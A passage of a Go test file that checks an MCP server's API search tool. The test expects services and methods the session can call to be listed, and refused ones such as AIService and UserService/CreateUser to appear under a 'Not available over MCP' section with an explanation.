	listing := searchAPIOnSession(ctx, t, session, map[string]any{"service": "AIService"})
	a.Contains(listing, "AIService is not available over MCP")
	a.NotContains(listing, "Found ")
	a.Contains(listing, "AIService/Chat")

	// servedAndUnavailable splits a mixed service's listing at the section that
	// names what MCP cannot do.
	servedAndUnavailable := func(service string) (string, string) {
		listing := searchAPIOnSession(ctx, t, session, map[string]any{"service": service})
		served, unavailable, ok := strings.Cut(listing, "## Not available over MCP")
		a.True(ok, "%s names what MCP cannot do", service)
		return served, unavailable
	}

	served, unavailable := servedAndUnavailable("UserService")
	for _, method := range []string{"GetCurrentUser", "GetUser", "ListUsers"} {
		a.Contains(served, "UserService/"+method)
	}
	for _, method := range []string{"CreateUser", "UpdateEmail"} {
		a.NotContains(served, "UserService/"+method,
			"search_api must not offer UserService/%s, which the session can never call", method)
		a.Contains(unavailable, "UserService/"+method)
	}

	// A mint the user can confirm is on the menu, and says which tool asks.
	served = searchAPIOnSession(ctx, t, session, map[string]any{"service": "WorkloadIdentityService"})
	a.Contains(served, "WorkloadIdentityService/CreateWorkloadIdentity")
	a.Contains(served, "through the administer_workspace tool")

	// The service list is the entry point into discovery, and a service whose
	// every method is refused leaves the menu for the list of what MCP cannot do.
	services := searchAPIOnSession(ctx, t, session, map[string]any{})
	available, unavailableServices, ok := strings.Cut(services, "## Not available over MCP")
	a.True(ok, "the service list names what MCP cannot do")
	a.NotContains(available, "**AIService**")
	a.Contains(unavailableServices, "**AIService**")
	a.Contains(available, "DatabaseService", "positive control: services the ceiling serves stay listed")
	a.Contains(available, "UserService", "a service keeping any served method stays listed")

	// Still resolvable by operation ID, and a call still reaches the gate.
	for _, operation := range []string{
		"UserService/CreateUser",
		"UserService/UpdateEmail",
	} {
		detail := searchAPIOnSession(ctx, t, session, map[string]any{"operationId": operation})
		a.Contains(detail, "Not available over MCP", "%s says why instead of showing a schema", operation)
		a.NotContains(detail, "Unknown operationId",
			"%s must stay resolvable so the denial can explain itself", operation)
	}
}
